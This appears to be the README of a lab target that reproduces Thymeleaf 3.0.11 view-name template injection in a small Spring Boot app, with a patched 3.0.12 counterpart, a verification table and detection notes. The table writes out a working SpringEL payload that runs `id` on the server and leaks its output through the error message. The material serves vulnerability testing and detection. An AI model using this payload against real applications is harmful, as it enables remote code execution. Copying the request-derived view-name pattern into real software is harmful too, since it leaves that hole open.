# thymeleaf-3.0.11-view-name-template-injection

> One minimal Spring Boot MVC app with Thymeleaf views whose controller derives
> the view name from the request, built from source in both states. The only
> difference is the Thymeleaf version (3.0.11.RELEASE vulnerable,
> 3.0.12.RELEASE patched).

## Design
`src/` is a Spring Boot 2.2.12.RELEASE app (`src/pom.xml`,
`spring-boot-starter-web` on Tomcat plus `spring-boot-starter-thymeleaf`) with
one controller and three handlers:

- `GET /` renders `index`;
- `GET /path?lang=<lang>` returns `"user/" + lang + "/welcome"`, a view name
  built from a request parameter (templates exist for `en` and `de`);
- `GET /doc/{document}` returns `void`, so Spring MVC's
  `RequestToViewNameTranslator` uses the request path (`doc/<document>`, with
  the file extension stripped) as the view name (a template exists for
  `readme`).

Both patterns are the ones described in the public research. `ThymeleafView`
treats a view name containing `::` as a fragment expression and runs the
standard preprocessing step on it, so a `__${...}__` section of the name is
evaluated as SpringEL before the template is looked up. Nothing else is
configured: there is no `application.properties`, and the error body the
probes read is Spring Boot 2.2's default error response, which includes the
exception message.

`src/THYMELEAF_VERSION` selects the version passed to Maven
(`-Dthymeleaf.version`, the property Spring Boot's dependency management reads
for both `thymeleaf` and `thymeleaf-spring5`):

- vulnerable builds with `3.0.11.RELEASE`, which is also what Spring Boot
  2.2.12 manages by default;
- patched overlays `files/patched/THYMELEAF_VERSION` with `3.0.12.RELEASE`.

The build asserts that the boot jar holds exactly `thymeleaf-<v>.jar` and
`thymeleaf-spring5-<v>.jar` for the selected version and that Spring Boot is
2.2.12.RELEASE. Spring Boot, Spring Framework, Tomcat, JDK, app code and
templates are identical. The app runs as the unprivileged user `welcome`
(uid 1001).

## Verification
| request | vulnerable (3.0.11) | patched (3.0.12) |
| --- | --- | --- |
| `GET /path?lang=de` (control) | 200 `Willkommen im Portal` | 200 `Willkommen im Portal` |
| `GET /doc/readme` (control) | 200 `Portal readme` | 200 `Portal readme` |
| `GET /path?lang=__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).next()}__::.x` | 500 `Error resolving template [user/uid=1001(welcome)]` | 500 `Invalid template name specification: 'user/__${new java.util.Scanner...'`, no `uid=1001` |
| `GET /doc/__${...same expression...}__::x.y` | 500 `Error resolving template [doc/uid=1001(welcome)]` | 500 `View name is an executable expression, and it is present in a literal manner in request path or parameters, which is forbidden for security reasons.`, no `uid=1001` |
| exec `id` | (not run) | prints `uid=1001(welcome)` |

The requests are sent percent-encoded (`raw_path`). On the vulnerable state
the expression runs `id` on the server and its first output token becomes
part of the view name, which Thymeleaf then fails to resolve and names in the
error, so the command output comes back in the response. `id` only reads the
process identity; nothing is written.

The patched state shows the two changes of the fixed release, one per
handler. For `/doc/...` the view name appears literally in the request path,
so the view refuses to execute it as a fragment expression at all. For
`/path` the view name is longer than the parameter value, so it is still
parsed, but the expression is evaluated in the restricted mode that rejects
object instantiation and static class access, and the request fails without
running anything. The controls show that ordinary views still render, and the
exec shows that `id` is available and would print the marker, so its absence
comes from the library refusing the expression.

On the patched state an expression without `new` or `T(...)` in the `lang`
parameter (for example `__${7*7}__::.x`) is still preprocessed (the error
names `user/49`). That residue was closed by later Thymeleaf releases under
separate identifiers and is outside this target; the probes assert the
command execution proof only.

## Detection
`detection: custom-only`. No scanner template in the local nuclei-templates
checkout (searched 2026-12-25, nuclei v3.11.1) sends a `__${...}__::` view
name payload. The closest one, the DAST template `thymeleaf-oob`, fuzzes
query values with plain `${...}` expressions and waits for a DNS callback; it
was run with `-dast` against `/path?lang=en` on both states and reported
0 hits on each, because a view name without `::` is never parsed as an
expression.

## Provenance
Thymeleaf comes from the upstream 3.0.11.RELEASE and 3.0.12.RELEASE artifacts
on Maven Central; the app around it is written for this target. The two
handler shapes follow the examples in the
[Spring View Manipulation research](https://github.com/veracode-research/spring-view-manipulation);
the target does not use its code. The bases are the official `maven` and
`eclipse-temurin` images (multi-arch).

## Building / running notes
The build downloads the pinned dependencies from Maven Central with
`--strict-checksums` and takes a minute or two; it runs natively on amd64 and
arm64. `files/patched/THYMELEAF_VERSION` ends with one extra newline so the
per-state files differ in size; the build strips whitespace from the value.

To refresh the base digests:

```bash
docker buildx imagetools inspect maven:3.9.9-eclipse-temurin-8
docker buildx imagetools inspect eclipse-temurin:8u442-b06-jre
```

<!-- No CVE facts, severity, or version boundaries here; see contract.yaml metadata. -->
